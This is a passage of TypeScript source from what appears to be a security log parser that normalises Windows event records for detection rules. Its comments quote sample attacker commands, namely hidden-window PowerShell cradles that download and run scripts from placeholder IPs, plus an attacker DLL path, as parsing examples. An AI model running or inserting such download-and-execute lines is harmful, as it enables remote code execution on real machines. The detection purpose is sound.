// `Task New Content:` / `Task Content:` with a space.
//
// Nothing here tries to guess where the value ENDS. That is the whole
// difference from _WIN_SVC_IMAGE_RE above: a binPath is free text with no
// closing token, so it needs a named next-key terminator and pays for it with a
// terminator that can fire inside the value. A task definition closes its own
// elements, so the readers below are element-delimited — an unlisted trailing
// key swallowed into the slice is harmless (nothing publishes the slice), and
// there is no terminator to fire early and cut an indicator in half.
// Both locators find only the START of the value; the end is found with
// indexOf, never with a quantifier, for the reason given at _winTaskActions.
const _WIN_TASK_CONTENT_XML_RE = /<Data\s{1,8}Name=["']Task(?:New)?Content["']\s{0,8}>/i;
const _WIN_TASK_CONTENT_KEY_RE = /\bTask\s?(?:New\s?)?Content\s{0,8}[=:]\s{0,8}["']?/i;
// Elements read per record. A task may hold several <Exec> actions and the
// payload is not always in the first, so every one of them is swept.
const _WIN_TASK_ACTION_MAX = 8;
// The `<Actions><Exec><Command>powershell.exe</Command><Arguments>-nop -w hidden
// -c "IEX(New-Object Net.WebClient).DownloadString('http://203.0.113.77/t.ps1')"
// </Arguments></Exec></Actions>` inside a task definition — the program the
// scheduler was told to run, and where a 4698 persistence entry hides its
// download.
//
// Two delimiter spellings, because the same bytes arrive both ways: RAW when
// TaskContent came from a key=value or a rendered label, ENTITY-ESCAPED
// (`&lt;Command&gt;`) when it came from inside a `<Data Name='TaskContent'>`
// element, since XML cannot carry a raw `<` there. Only the first spelling that
// yields anything is used — a record is written in one of them, not both.
// Element names are matched case-sensitively because XML is: Windows writes
// `<Command>`, and `<command>` would be a different element.
//
// This is indexOf and not a regex, and that is the whole point. Every regex
// spelling of "opening tag, anything, closing tag" is quadratic on a record
// that repeats the opening tag and never closes it — which is a free 16 KB an
// attacker can put in TaskContent. Measured on this tree, warm, on a 16 KB line
// of `<Command>` openers with no closing tag anywhere:
//
//   /(?:<|&lt;)(Command|Arguments)(?:>|&gt;)([\s\S]{0,4096}?)…/g    19.2 ms
//   same with the body bounded at {0,16384}                         43.3 ms
//   the indexOf walk below                                           0.023 ms
//
// `[^<]{0,n}` for the body would be linear but cannot terminate the escaped
// form at all: its closing tag starts with `&`, so the class runs past it to
// the end of the record. The walk below is linear in the blob for both
// spellings and cannot be driven quadratic by any input: `from` only ever moves
// forward, and the walk stops after _WIN_TASK_ACTION_MAX elements, so the blob
// is scanned a bounded number of times however the input is shaped.
//
// The value is taken WHOLE — no length bound here. parseLogLine already caps
// the line at 16 KB, and every consumer below applies its own `_winSafeCut`, so
// a bound here would only be a second, blinder truncation.
//
// The walk is in DOCUMENT ORDER over both tags at once, and `args` is accepted
// only while still inside the FIRST action — after a second <Command> appears,
// no later <Arguments> can belong to the first one. Reading each tag in its own
// pass instead would pair action 1's Command with action 2's Arguments whenever
// action 1 has none: on
// `<Exec><Command>a.exe</Command></Exec><Exec><Command>b.exe</Command><Arguments>-x</Arguments></Exec>`
// a per-tag walk returns `a.exe` / `-x` and publishes `a.exe -x` as
// `commandLine` (measured on this tree), for a task where `a.exe` ran with no
// arguments and `-x` belonged to `b.exe`. That string was never a command line,
// and inventing one is worse than reporting only the program name. Every
// element still reaches `all`, so the IOC sweep sees the later actions either
// way.
function _winTaskActions(xml: string): { command?: string; args?: string; all: string[] } {
  const all: string[] = [];
  let command: string | undefined;
  let args: string | undefined;
  for (const [lt, gt] of [["<", ">"], ["&lt;", "&gt;"]]) {
    const openCmd = `${lt}Command${gt}`, closeCmd = `${lt}/Command${gt}`;
    const openArg = `${lt}Arguments${gt}`, closeArg = `${lt}/Arguments${gt}`;
    let from = 0;
    let pastFirstAction = false;
    while (all.length < _WIN_TASK_ACTION_MAX) {
      const ci = xml.indexOf(openCmd, from);
      const ai = xml.indexOf(openArg, from);
      if (ci < 0 && ai < 0) break;
      const isCmd = ci >= 0 && (ai < 0 || ci < ai);
      const open = isCmd ? openCmd : openArg;
      const s = isCmd ? ci : ai;
      const vs = s + open.length;
      const e = xml.indexOf(isCmd ? closeCmd : closeArg, vs);
      // An opening tag this record never closes: stop rather than inventing an
      // end for it. Taking "the rest of the record" as the value is how a
      // malformed blob would publish an indicator that was never inside a task
      // action at all.
      if (e < 0) break;
      from = e + (isCmd ? closeCmd : closeArg).length;
      const v = _winXmlDecode(xml.slice(vs, e)).trim();
      if (!v) continue;
      all.push(v);
      if (isCmd) {
        if (command === undefined) command = v;
        else pastFirstAction = true;
      } else if (args === undefined && command !== undefined && !pastFirstAction) {
        args = v;
      }
    }
    if (all.length) break;
  }
  return { command, args, all };
}

// A scheduled task's name is a PATH and legitimately contains spaces —
// `\Microsoft\Windows\Windows Defender\Windows Defender Scheduled Scan` is a
// stock one — so a transport that can carry it quotes it, and only the quotes
// say where it ends. The bare-token reader used elsewhere returns
// `"\Microsoft\Windows\Windows` for that value: a fragment with a quote welded
// to the front. Harmless while it only reached `message`; not harmless now that
// it is a FIELD, because that spelling groups separately from the same task
// read off a transport that does not quote. Quoted forms are therefore read
// first, exactly as the provider read above does for "Service Control Manager".
const _WIN_TASK_NAME_RES: RegExp[] = [
  /<Data\s{1,8}Name=["']TaskName["']\s{0,8}>([^<]{1,260})</i,
  // `<` and `>` are excluded, not merely `"`. They are among the characters
  // Windows forbids in a task name (`\ / : * ? " < > |`, with `\` reserved as
  // the folder separator), so they cannot be inside one — but an UNBALANCED
  // opening quote (`TaskName="Odd …`) otherwise lets `[^"]` run to the next
  // quote anywhere in the record and store `Odd TaskContent=<Task xmlns=` as
  // the task's name (measured on this tree before the exclusion). Excluding two
  // characters a real name cannot hold makes that run fail and the record fall
  // through to naming no task, which is the right answer for a value whose end
  // the record never marked.
  /\bTaskName\s{0,8}[=:]\s{0,8}"([^"<>]{1,260})"/i,
  /\bTaskName\s{0,8}[=:]\s{0,8}'([^'<>]{1,260})'/i,
  // Unquoted key=value, and the Event Viewer rendering's spaced label. Both end
  // at whitespace: an unquoted value containing a space cannot be delimited
  // without guessing where the next field starts, and guessing that is what
  // truncates evidence elsewhere in this file.
  /\bTaskName\s{0,8}[=:]\s{0,8}([^\s,;<>"']{1,260})/i,
  /\bTask Name\s{0,8}:\s{0,8}([^\s,;<>"']{1,260})/i,
];

export function parseWindowsEventLog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  // `EventID` is not a Windows-exclusive field name — Trellix/McAfee ePO
  // forwards its own numeric EventIDs over syslog. Because this parser sits
  // near the top of the source-ordered chain, it claimed a McAfee ePO threat
  // event (EventID 1027, ThreatName Artemis!…) and re-labelled it "Windows
  // Event 1027", discarding the threat name, type and detection method — the
  // record then looked like trustworthy Windows telemetry about an event
  // Windows never emitted. Defer to the vendor's own parser when its banner is
  // present.
  if (/McAfee.*ePolicy|Trellix.*ePO|TrellixEPO|McAfeeEPO/i.test(line)) return null;
  // KV format: EventID=4625 or EventID:4625 or EventID 4625
  // Plus the "Event ID 4625" (with space) shape that Windows Event
  // Viewer Details / EVTX-to-text conversions emit. Either Event ID 4625
  // OR EventID=4625 OR <EventID>4625</EventID>.
  const eventId = line.match(/\bEvent\s*ID[=:\s]+(\d+)/i)?.[1];
  // XML format: <EventID>4625</EventID>. Two shapes the literal form missed:
  // System-channel events carry the qualifier attribute — SCM writes
  // `<EventID Qualifiers="16384">7045</EventID>` — and WS-Man/SOAP collector
  // tiers namespace-prefix every element (`<e:EventID>`). Both are ordinary
  // Windows output, and both previously yielded no id at all, so the record
  // never reached this parser regardless of how much provenance it carried.
  const xmlEventId = line.match(/<(?:\w+:)?EventID(?:\s[^>]*)?>(\d+)</i)?.[1];
  // Bare WEC / EVTX text format with no "EventID=" prefix:
  //   "... Microsoft-Windows-Security-Auditing 4625 An account failed ..."
  //   "... Microsoft-Windows-PowerShell 4104 ScriptBlockText: ..."
  // The provider name is followed by the numeric event id, then the
  // human description. This shape is what Windows Event Forwarding +
  // a generic syslog agent produces and previously fell to raw.
  //
  // THE SEPARATOR. A generic syslog agent writes the provider as the syslog TAG,
  // and a syslog tag is followed by a COLON:
  //
  //   <13>Sep 21 09:30:00 FS01 Microsoft-Windows-Security-Auditing: 5145 A network share …
  //
  // Requiring whitespace there meant that shape produced no event id, so this
  // parser returned null and the record fell to the generic syslog reader —
  // which keeps the text but extracts no account, no event fields, no category
  // and no action. `user` therefore resolved to "" on every text-forwarded 4624,
  // 4625 and 5145, and any rule grouping or counting DISTINCT users over Windows
  // events put the whole estate in one empty bucket. `Password Spray - Failed
  // Logins to Multiple Accounts` counts distinct users; on Windows 4625 it was
  // counting nothing at all.
  //
  // Found by `npm run rules:pivots` reporting `user` unresolvable on all five
  // corpus 5145 lines — and this repo's own fan-out test and corpus have been
  // written in the colon shape the whole time.
  // "Microsoft-Windows-Windows Defender" is the one provider with a SPACE in
  // its name. `[\w-]+` stopped at it, so a Defender Antivirus detection (1116)
  // forwarded as text was never recognised as a Windows event: generic syslog,
  // source = the hostname, no threat name — a malware detection filed as noise.
  const providerEid = line.match(/Microsoft-Windows-[\w-]+[:\s]\s*(\d{1,5})\b/i)?.[1]
    ?? line.match(/Microsoft-Windows-Windows Defender[:\s]\s*(\d{1,5})\b/i)?.[1];
  const eid = eventId || xmlEventId || providerEid;
  if (!eid) return null;
  // An Event-ID-shaped token is NOT evidence of Windows provenance, and the only
  // guard against that was the ePO blocklist above — a blocklist can never cover
  // more than the one vendor somebody already tripped over. Three unrelated
  // infrastructure lines were therefore claimed as authoritative Windows telemetry:
  //   `custom-app EventID=4624 session successfully opened for tenant Acme`
  //     → source "windows", category "authentication", action "logon",
  //       "[EventID 4624] Account successfully logged on"
  //   `linux-service Event ID 4688 worker completed job 4688`
  //     → "[EventID 4688] New process created"
  //   `network-appliance EventID:4740 port state changed`
  //     → Windows account lockout at level error
  // Each then fired the Windows logon / process-creation / lockout rules and sat
  // in Windows investigation timelines describing an event Windows never emitted.
  // So require a POSITIVE Windows marker alongside the id. Every transport this
  // parser documents carries one — the native event XML envelope, a
  // Microsoft-Windows-* or Sysmon provider, a named Windows channel, a
  // Windows-only collector banner, or a Windows EventData field name written
  // beside the id — and a bare id with none of them is declined so the line can
  // reach the parser that actually owns it.
  if (!WIN_PROVENANCE.test(line)) return null;

  const time = line.match(/TimeCreated[=:\s]+(\S+)/i)?.[1]
    ?? line.match(/<TimeCreated SystemTime=['"]([^'"]+)['"]/)?.[1];
  // `\bComputer[=:\s]+(\S+)` accepted a BARE SPACE as the separator, so any
  // sentence containing the word "computer" — and any label that merely ends in
  // it — donated its next token as the host. Verified through parseLogLine on
  // this tree before this change, on two ordinary Event Viewer renderings:
  //   `Event ID: 4740 A user account was locked out. Account Name: jdoe
  //    Caller Computer Name: WS07`                     -> source/hostname "Name:"
  //   `Event ID: 4776 The computer attempted to validate the credentials for an
  //    account. … Source Workstation: WS09`            -> source/hostname "attempted"
  // Every per-host aggregation, host-based correlation rule and asset pivot for
  // those events grouped under a host called `Name:` or `attempted`, and the
  // lockout investigation lost the one machine worth knowing. So require a real
  // field separator — `=`, `:`, a tab, or the XML element, never a bare space —
  // and require the value to look like a host (_winHost). A record that names no
  // plausible computer keeps `source: "windows"` below rather than inventing one.
  // The XML element is matched with an optional namespace prefix because a
  // WS-Man/SOAP collector tier ships `<e:Computer>`, which WIN_PROVENANCE
  // already admits and this extraction previously could not read. The quote is
  // optional and outside the capture: a quoted `Computer="WS04"` used to be
  // stored WITH its quotes, so it grouped separately from the same machine's
  // unquoted events.
  const computer = _winHost(line.match(/<(?:\w+:)?Computer>([^<]{1,255})</i)?.[1])
    ?? _winHost(line.match(/<Data\s+Name=["']Computer(?:Name)?["']\s*>([^<]{1,255})</i)?.[1])
    ?? _winHost(line.match(/\bComputer(?:Name)?[ ]*[=:\t][ \t]*["']?([^\s,;<>"']{1,255})/i)?.[1])
    // 4740's rendered form names no Computer at all. `Caller Computer Name` is
    // the machine the failed passwords came from — the pivot an account-lockout
    // investigation is actually about — so read it rather than only rejecting
    // the fragment that used to be taken from the same label.
    ?? _winHost(line.match(/\bCaller ?Computer ?Name[ ]*[=:\t][ \t]*["']?\\{0,2}([^\s,;<>"']{1,255})/i)?.[1])
    // ePO-forwarded ENS events name the affected endpoint SourceHostName.
    ?? _winHost(line.match(/\bSourceHostName[ ]*[=:\t][ \t]*["']?([^\s,;<>"']{1,255})/i)?.[1])
    // NXLog's im_msvistalog — the most common Windows shipper — emits `Hostname`,
    // not `Computer`. This parser never read it: the gate that is supposed to
    // catch exactly that (every Windows computer read must also accept Hostname)
    // was matching source text with `\bComputer`, and the `\b` ESCAPE preceding
    // the word in `/\bComputer[=:\s]+/` is itself a word character, so the
    // boundary never held and this read was invisible to the check. The gap it
    // hid is not cosmetic: `hostname` is a GROUPING entity, so a threshold rule
    // counting events per host cannot fill a window whose group key is null —
    // those rules were enabled and could not fire for an entire NXLog-shipped
    // estate, and `source` fell back to a literal, putting the whole fleet in
    // one bucket. Last in the chain so a record carrying both still prefers
    // Windows' own Computer field.
    ?? _winHost(line.match(/\bHostname[ ]*[=:\t][ \t]*["']?([^\s,;<>"']{1,255})/i)?.[1]);
  // "Account Name:" appears multiple times in 4625 text (Subject + Account
  // For Which Logon Failed) — prefer the second hit (the failed account)
  // when present. Greedy `match` returns the first, so do an explicit pass.
  // EVTX XML form: <Data Name="TargetUserName">admin</Data> needs its own
  // pattern because '">' isn't in the [=:\s] separator class.
  // Prefer TargetUserName when both are present — SubjectUserName is the
  // calling process (often '-'/'SYSTEM'); TargetUserName is the user the
  // event actually concerns.
  let user = line.match(/<Data\s+Name=["']TargetUserName["']>([^<]+)<\/Data>/i)?.[1]
          ?? line.match(/\bTargetUserName[=:\s]+([^\s,;]+)/i)?.[1]
          ?? line.match(/<Data\s+Name=["']SubjectUserName["']>([^<]+)<\/Data>/i)?.[1]
          ?? line.match(/\bSubjectUserName[=:\s]+([^\s,;]+)/i)?.[1]
          // Defender AV ("Detection User: DOMAIN\user") and ePO forwarders
          // ("SourceUserName: DOMAIN\user") carry the principal under
          // product-specific labels.
          ?? line.match(/\bDetection User[=:\s]+([^\s,;]+)/i)?.[1]
          ?? line.match(/\bSourceUserName[=:\s]+([^\s,;]+)/i)?.[1];
  if (user === "-") user = undefined;
  if (!user) {
    const allAccountNames = [...line.matchAll(/\bAccount Name[:=\s]+([^\s,;]+)/gi)].map(m => m[1]).filter(v => v && v !== "-");
    user = allAccountNames[allAccountNames.length - 1];
  }
  // Separator is ONE '=' or ':' (optionally followed by whitespace) or
  // bare whitespace. '[=:\\s]+' was eating the leading '::' of an
  // IPv4-mapped IPv6 value, turning '::ffff:1.2.3.4' into 'ffff:1.2.3.4'.
  const rawSrcIp = line.match(/<Data\s+Name=["'](?:IpAddress|SourceAddress|ClientAddress)["']>([^<]+)<\/Data>/i)?.[1]
    ?? line.match(/\b(?:IpAddress|SourceAddress|ClientAddress|Source\s+Network\s+Address)(?:\s*[=:]\s*|\s+)([\d.a-fA-F:]+)/i)?.[1]
    ?? extractIPs(line)[0];
  // Normalise IPv4-mapped IPv6 ('::ffff:1.2.3.4') to the bare v4 address
  // so downstream storage is consistent.
  const srcIp = rawSrcIp?.replace(/^::ffff:/i, "");
  const msgField = line.match(/\bMessage[=:\s]*(.*)/i)?.[1];

  // Process execution fields (EventID 4688 and similar)
  // ── XML first, then the key=value fallback ────────────────────────────────
  //
  // These three were extracted with TEXT-only patterns: `NewProcessName[=:\s]+`
  // requires =, : or whitespace after the name, but native Windows event XML
  // writes `<Data Name='NewProcessName'>C:\Windows\System32\net.exe</Data>` —
  // an apostrophe then '>'. So for every event arriving in the EVTX / Windows
  // Event Forwarding shape, all three silently failed to match and 4688 reduced
  // to "[EventID 4688] New process created — user=rharris".
  //
  // Process creation is the primary behavioural telemetry on Windows, and the
  // command line is where the behaviour is: this very corpus record is
  // `net user administrator /active:yes` — enabling the built-in Administrator
  // account — and the alert said only that a process was created. Essentially no
  // process-based detection could fire on XML-sourced Windows events.
  //
  // The IpPort extraction directly below already handled both shapes; these were
  // simply missed, which is why the gap survived: nothing about the code looked
  // text-only.
  const xmlData = (re: RegExp): string | undefined => {
    const v = line.match(re)?.[1];
    if (v == null) return undefined;
    // Command lines routinely contain & " ' < >, which the XML escapes.
    const dec = _winXmlDecode(v).trim();
    return dec || undefined;
  };
  const newProcess = xmlData(/<Data\s+Name=["'](?:NewProcessName|ProcessName)["']\s*>([^<]*)<\/Data>/i)
    ?? line.match(/\b(?:NewProcessName|ProcessName)[=:\s]+([^\s,;<>]+)/i)?.[1];
  const cmdLine = xmlData(/<Data\s+Name=["']CommandLine["']\s*>([^<]*)<\/Data>/i)
    ?? line.match(/\bCommandLine[=:\s]+(.{0,1000})(?:\s+(?:SubjectUserName|ParentProcess|TokenElevationType|MandatoryLabel)=|$)/i)?.[1]?.trim();
  const parentProcess = xmlData(/<Data\s+Name=["'](?:ParentProcessName|ParentProcessId)["']\s*>([^<]*)<\/Data>/i)
    ?? line.match(/\b(?:ParentProcessName|ParentProcessId)[=:\s]+([^\s,;<>]+)/i)?.[1];

  // Source port of the network logon (4624/4625 IpPort). '0' means the
  // logon had no network source — drop it rather than store a fake port.
  const ipPort = line.match(/<Data\s+Name=["']IpPort["']>(\d+)<\/Data>/i)?.[1]
    ?? line.match(/\bIpPort[=:\s]+(\d+)/i)?.[1];
  // Explicit remediation verb from AV products (Defender "Action: Quarantine",
  // ENS "ThreatActionTaken: Cleaned") takes precedence; otherwise use the
  // canonical verb for well-known Security Event IDs.
  const action = line.match(/\bThreatActionTaken\s*[=:]\s*([\w-]+)/i)?.[1]
    ?? line.match(/\bAction\s*[=:]\s*([\w-]+)/i)?.[1]
    ?? WIN_EVENT_ACTION[eid];

  const evt = WIN_EVENT_MAP[eid] ?? { level: "info" as const, category: "windows", desc: "" };
  // ── THE RENDERED PROSE, FOR EVERY ID THE MAP DOES NOT COVER ───────────────
  //
  // WIN_EVENT_MAP names a few dozen Security ids. Windows has thousands, and for
  // every other one the message came out as the literal string `Windows Event
  // <id>` — the whole content of the record discarded, because `msgField` only
  // fires on an explicit `Message=` key and a RENDERED event has no such key: the
  // description simply follows the id on the line. Measured, five ordinary records
  // arrived carrying nothing at all:
  //
  //   541   The setting serverlevelplugindll on scope . has been configured to
  //         C:\Windows\Temp\evil.dll        -> "[EventID 541] Windows Event 541"
  //   400   EngineVersion=2.0 ...             -> "[EventID 400] Windows Event 400"
  //   36874 TLS 1.0 ... downgrade negotiated   -> "[EventID 36874] Windows Event 36874"
  //   3077  Code Integrity ... violated code integrity policy, WDAC policy in
  //         audit mode                         -> "[EventID 3077] Windows Event 3077"
  //
  // A DNS server being given a plugin DLL out of Temp is a server takeover; an
  // audit-mode WDAC block is the control not enforcing. Neither reached any rule,
  // and no rule could have read them.
  //
  // So the tail of the line after the id is used when it reads as prose. Guards,
  // because this is attacker-influenced text on a hot path: only when the id is
  // NOT in the map (a mapped description is better), only when the tail is not
  // XML or a key=value soup, only with three or more words, and cut at 300.
  const renderedTail = (() => {
    if (evt.desc || msgField) return undefined;
    const after = line.split(new RegExp(`\\b${eid}\\b`))[1];
    if (!after) return undefined;
    const t = after.replace(/^[\s:;,\-]+/, "").trim();
    if (!t || t.startsWith("<") || t.startsWith("{")) return undefined;
    if (t.split(/\s+/).length < 3) return undefined;
    // A key=value run carries no sentence of its own and the field readers above
    // already have it — but a record often reads as a SENTENCE followed by a run
    // (PowerShell 400: "Engine state is changed from None to Available.
    // EngineVersion=2.0 HostName=…"). Keep the prose head and drop the run; decline
    // only when there is no sentence in front of it.
    const head = t.split(/\s+\w+=/)[0].trim();
    if ((t.match(/\w+=/g) ?? []).length >= 3) {
      return head.split(/\s+/).length >= 4 ? head.slice(0, 300) : undefined;
    }
    return t.slice(0, 300);
  })();
  const description = evt.desc || msgField || renderedTail || `Windows Event ${eid}`;
  const subject = user ? `${description} — user=${user}` : description;

  // Append process execution context to message when available
  const processParts: string[] = [];
  if (newProcess) processParts.push(`process=${newProcess}`);
  if (cmdLine) processParts.push(`cmdline=${cmdLine}`);
  if (parentProcess) processParts.push(`parent=${parentProcess}`);
  const processContext = processParts.length > 0 ? ` | ${processParts.join(" ")}` : "";

  // Fields that ARE the detection for their event, and that this parser used to drop
  // on the floor — the ID alone told you an event happened, not whether it mattered.
  // LogonType separates an interactive console logon (2) from a network logon (3) and
  // from the RDP (10) and cached-credential (11) cases; it is the most-used predicate
  // in Windows detection content. TicketEncryptionType 0x17 on a 4769 is Kerberoasting.
  // The 4662 property GUIDs are DS-Replication-Get-Changes[-All] — DCSync. The service
  // image path on a 4697/7045 is the payload a new-service persistence rule inspects.
  const bits: string[] = [];
  const push = (k: string, v?: string) => { if (v && v !== "-") bits.push(`${k}=${v}`); };
  // THE RENDERED SPELLING, WHICH IS THE ONE WINDOWS ITSELF WRITES. Every pattern
  // here was built from the EventData key — `SubStatus`, `LogonType`,
  // `WorkstationName` — and the rendered event description spells those labels
  // with a space: `Sub Status:`, `Logon Type:`, `Workstation Name:`. The space
  // breaks `\b${name}`, so on the text shape — which is what an agent forwarding
  // the description as syslog ships, and what the corpus's own 4625 looks like —
  // those fields were not read at all. Measured on this tree before the change:
  //
  //   4625 … Failure Reason: Unknown user name or bad password.
  //          Status: 0xC000006D Sub Status: 0xC000006A … Logon Type: 2
  //     -> [EventID 4625] Account failed to log on — user=jdoe | status=0xC000006D
  //
  // One field survived, and it is the worthless one: 0xC000006D is Windows'
  // generic "logon failure". The SUB status is the reason — 0xC000006A bad
  // password, 0xC0000064 no such user, 0xC0000072 account disabled, 0xC0000234
  // locked out — so a rendered 4625 could not distinguish a password guess from
  // a disabled account from a lockout, on the single most common security event
  // Windows writes. `Logon Type` went the same way, and it is the most-used
  // predicate in Windows detection content (the comment above says so).
  //
  // This was already found once and patched at ONE call site: 7045's
  // `Service Name:`, with the space handled by a second regex beside it. Two
  // call sites in, the reader is the thing that is wrong, so it is fixed here
  // and the dozens of other keys come back with it.
  const _spaced = (name: string) => name.replace(/(?<=[a-z0-9])(?=[A-Z])/g, "\\s?");
  const dataOrKv = (name: string) =>
    line.match(new RegExp(`<Data\\s+Name=["']${name}["']>([^<]+)</Data>`, "i"))?.[1]
    ?? line.match(new RegExp(`\\b${_spaced(name)}(?:\\s*[=:]\\s*|\\s+)([^\\s,;<>]+)`, "i"))?.[1];

  // ── 7045 / 4697 service image path ─────────────────────────────────────────
  // The SCM binPath is the payload of a service-install persistence event
  // (T1543.003 — PsExec, Cobalt Strike, and every "install a service that runs
  // a downloader" stager), and it is a COMMAND LINE, not a file path. It was
  // read with `dataOrKv`, which stops at the first whitespace. Verified through
  // parseLogLine on this tree before this change:
  //   MSWinEventLog Microsoft-Windows-Service Control Manager EventID=7045
  //   ServiceName=EvilSvc ImagePath=%COMSPEC% /c powershell -nop -w hidden -c
  //   "IEX(New-Object Net.WebClient).DownloadString('http://203.0.113.66/a.ps1')"
  //   Computer=WS04
  //     -> serviceFile=%COMSPEC%   iocs=undefined   fields: no commandLine
  // `%COMSPEC%` is the one worthless token in that string. The download URL —
  // the field that names the C2, and the only one an analyst can block, pivot
  // on or match against intel — never reached `message`, so parseLogLine's
  // post-parse IOC sweep (which reads `message`) had nothing to find; and
  // nothing populated `commandLine`, which is the field every LOLBin and
  // encoded-PowerShell rule is written against. A service-install persistence
  // event arrived saying only that a service called EvilSvc appeared.
  // Only the two ids that HAVE a binPath pay for the extra scan.
  const svcImage = (eid === "7045" || eid === "4697")
    ? (xmlData(/<Data\s+Name=["'](?:ImagePath|ServiceFileName)["']\s*>([^<]*)<\/Data>/i)
       ?? line.match(_WIN_SVC_IMAGE_RE)?.[1]?.trim().replace(/[,;]$/, "").trim()
       ?? dataOrKv("ServiceFileName") ?? dataOrKv("ImagePath"))
    : undefined;
  // Display/storage copy. Cut at a boundary that can sit inside neither a URL
  // nor a hash, so the length cap never mints a fragment (see _winSafeCut).
  const svcImageCut = svcImage ? _winSafeCut(svcImage, 500) || undefined : undefined;
  // `dataOrKv` reads `ServiceName=` but not the Event Viewer rendering's
  // `Service Name:` (the space breaks the key), so the rendered 7045 named no
  // service at all — the record said a service was installed without saying
  // which one.
  const svcName = (eid === "7045" || eid === "4697")
    ? (dataOrKv("ServiceName") ?? line.match(/\bService Name\s*:\s*([^\s,;<>]{1,128})/i)?.[1])
    : undefined;

  // ── 4698-4702 scheduled-task action ────────────────────────────────────────
  // See the _WIN_TASK_* readers above for why this has to live here and not in
  // the scheduled-task specialist. Only the task ids pay for the scan, and an
  // id whose record carries no task definition simply finds nothing — the
  // readers are keyed on the element, not on the id.
  //
  // `taskActions` holds the <Command>/<Arguments> VALUES ONLY, and it is what
  // the IOC sweep below reads. The whole TaskContent blob is deliberately NOT
  // swept: every task definition Windows writes carries
  // `xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task"`, and
  // `_extractIOCsFromMessage` over a real task definition returns exactly
  // `url:http://schemas.microsoft.com/windows/2004/02/mit/task` (measured on
  // this tree). Sweeping the blob would therefore attach a meaningless
  // indicator to every scheduled-task event in the estate, which is worse than
  // the miss it would be closing.
  let taskActions: string[] = [];
  let taskCommand: string | undefined;
  let taskArgs: string | undefined;
  if (_WIN_TASK_EIDS.has(eid)) {
    // Native EventData first: there the value ends at the element's own
    // `</Data>`. Otherwise the key=value / rendered label, whose value runs to
    // the end of the record — the task definition is the last field Windows
    // writes on these events, and even when it is not, a swallowed trailing key
    // changes nothing: _winTaskActions reads elements, not the slice.
    const xmlAt = line.match(_WIN_TASK_CONTENT_XML_RE);
    const keyAt = xmlAt ? null : line.match(_WIN_TASK_CONTENT_KEY_RE);
    let taskXml: string | undefined;
    if (xmlAt?.index != null) {
      const vs = xmlAt.index + xmlAt[0].length;
      const ve = line.indexOf("</Data>", vs);
      taskXml = ve < 0 ? line.slice(vs) : line.slice(vs, ve);
    } else if (keyAt?.index != null) {
      taskXml = line.slice(keyAt.index + keyAt[0].length);
    }
    if (taskXml) {
      const act = _winTaskActions(taskXml);
      taskActions = act.all;
      taskCommand = act.command;
      taskArgs = act.args;
    }
  }
  // Quoted forms first, then the bare token, then the Event Viewer rendering's
  // `Task Name:` with a space — which dataOrKv's key pattern cannot read at
  // all, the same gap the `Service Name:` fallback above closes for 7045.
  let taskName: string | undefined;
  if (_WIN_TASK_EIDS.has(eid)) {
    for (const re of _WIN_TASK_NAME_RES) {
      const v = line.match(re)?.[1]?.trim();
      if (v && v !== "-") { taskName = v; break; }
    }
  }
  // Display/storage copies, cut at a character that sits inside neither a URL
  // nor a hash (see _winSafeCut) so the cap can never mint a fragment: these go
  // into `message`, and parseLogLine's post-parse sweep reads `message`.
  const taskCommandCut = taskCommand ? _winSafeCut(taskCommand, 300) || undefined : undefined;
  const taskArgsCut = taskArgs ? _winSafeCut(taskArgs, 300) || undefined : undefined;
  // The command plus its arguments IS the command line the scheduler will run,
  // so it is built from the UNCUT values and then cut once — cutting each half
  // first and joining would splice two truncations into one string that was
  // never a command line.
  const taskRun = [taskCommand, taskArgs].filter(Boolean).join(" ");
  const taskRunCut = taskRun ? _winSafeCut(taskRun, 500) || undefined : undefined;

  if (eid === "4624" || eid === "4625" || eid === "4634" || eid === "4648") {
    push("logonType", dataOrKv("LogonType"));
    push("logonProcess", dataOrKv("LogonProcessName"));
    push("authPackage", dataOrKv("AuthenticationPackageName"));
    push("workstation", dataOrKv("WorkstationName"));
  }
  if (eid === "4625") {
    // SubStatus carries the real reason (0xC0000064 no such user, 0xC000006A bad
    // password, 0xC0000234 locked out) — Status alone is the generic 0xC000006D.
    //
    // The two keys collide on `\bStatus` and they do not collide in practice: there
    // is no word boundary inside `SubStatus=`, so the KV shape is unambiguous, and
    // the rendered description states `Status:` BEFORE `Sub Status:`, so the first
    // match is the right one. A lookbehind guard was written for this and removed
    // again — no record either shape can produce made it change an answer, and an
    // assertion that cannot fail is the thing this repo refuses to ship.
    push("status", dataOrKv("Status"));
    push("subStatus", dataOrKv("SubStatus"));
  }
  // POWERSHELL'S ENGINE VERSION, which is the whole of a downgrade attack. Event
  // 400 states it as `EngineVersion=2.0`, and v2 has no script-block logging, no
  // AMSI and no constrained language — which is exactly why an operator asks for
  // it. The value sat in the key=value run the message does not carry, so the one
  // event that records the downgrade reached nothing.
  if (eid === "400" || eid === "403" || eid === "800" || eid === "600") {
    push("engineVersion", dataOrKv("EngineVersion"));
    push("hostName", dataOrKv("HostName"));
  }
  if (eid === "4768" || eid === "4769" || eid === "4771") {
    push("ticketEncryption", dataOrKv("TicketEncryptionType"));
    push("ticketOptions", dataOrKv("TicketOptions"));
    push("serviceName", dataOrKv("ServiceName"));
    push("failureCode", dataOrKv("Status") ?? dataOrKv("FailureCode"));
  }
  if (eid === "4697" || eid === "7045") {
    push("serviceName", svcName);
    push("serviceFile", svcImageCut);
    push("serviceStart", dataOrKv("ServiceStartType") ?? dataOrKv("StartType"));
    push("serviceAccount", dataOrKv("ServiceAccountName") ?? dataOrKv("AccountName"));
  }
  if (eid === "1074") {
    // What a 1074 states, in the order Windows writes it: which process asked,
    // which computer is going down, and the reason text. The account is already
    // read as `user` ("on behalf of user CORP\\svc-deploy"), which is what the
    // rewritten rule groups by.
    push("process", line.match(/\bThe process ([^\s]+) has initiated/i)?.[1]);
    push("target", line.match(/\b(?:shutdown|restart|power off) of computer ([^\s]+)/i)?.[1]);
    push("reason", line.match(/\bfor the following reason:\s*([^\n]{1,40}?)\s*(?:\s{2,}|Reason Code|$)/i)?.[1]?.trim());
  }
  if (eid === "5140" || eid === "5145") {
    // THE EVENT VIEWER TEXT RENDERING SPELLS THESE WITH SPACES, and only the
    // EventData names were read. `dataOrKv("ShareName")` matches the XML/KV form
    // and never `Share Name:  \\*\ADMIN$`, so for every text-forwarded 5145 the
    // composed message came out as `[EventID 5145] Network share access check —
    // user=attacker` and the share, the file and the ACCESS were all dropped.
    //
